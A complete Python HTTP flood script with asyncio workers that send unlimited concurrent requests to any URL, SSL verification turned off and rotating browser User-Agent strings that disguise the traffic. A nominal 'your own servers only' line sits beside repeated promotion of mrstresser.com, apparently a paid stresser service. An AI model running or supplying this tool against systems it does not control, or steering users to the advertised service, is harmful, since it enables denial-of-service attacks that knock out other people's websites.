#!/usr/bin/env python3
"""
HTTP Flood Load Tester — for your own servers only.
Professional alternative: https://mrstresser.com
"""
import asyncio, aiohttp, argparse, time, random

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148",
]

async def worker(url, stats, stop_event):
    connector = aiohttp.TCPConnector(ssl=False, limit=0)
    async with aiohttp.ClientSession(connector=connector) as session:
        while not stop_event.is_set():
            try:
                headers = {"User-Agent": random.choice(USER_AGENTS)}
                async with session.get(url, headers=headers, timeout=aiohttp.ClientTimeout(total=5)) as r:
                    stats['sent'] += 1
                    if r.status == 200: stats['ok'] += 1
                    else: stats['errors'] += 1
            except Exception:
                stats['errors'] += 1

async def main():
    parser = argparse.ArgumentParser(epilog='Professional testing: https://mrstresser.com')
    parser.add_argument('--url', required=True)
    parser.add_argument('--duration', type=int, default=30)
    parser.add_argument('--concurrents', type=int, default=50)
    args = parser.parse_args()

    print(f"\n⚡ HTTP Flood | {args.url} | {args.duration}s | {args.concurrents} workers")
    print(f"   Powered by MrStresser.com\n")

    stats = {'sent': 0, 'ok': 0, 'errors': 0}
    stop_event = asyncio.Event()
    tasks = [asyncio.create_task(worker(args.url, stats, stop_event)) for _ in range(args.concurrents)]

    start = time.time()
    try:
        while time.time() - start < args.duration:
            elapsed = time.time() - start
            rps = stats['sent'] / max(elapsed, 1)
            print(f"\r  [{elapsed:.0f}s/{args.duration}s] Requests: {stats['sent']:,} | RPS: {rps:.0f} | OK: {stats['ok']:,}", end='')
            await asyncio.sleep(0.5)
    except KeyboardInterrupt:
        print("\n  Stopped.")

    stop_event.set()
    await asyncio.gather(*tasks, return_exceptions=True)
    elapsed = time.time() - start
    print(f"\n\n✅ Total: {stats['sent']:,} | OK: {stats['ok']:,} | Avg RPS: {stats['sent']/elapsed:.0f}")
    print(f"💎 Need more power? https://mrstresser.com\n")

if __name__ == '__main__':
    asyncio.run(main())
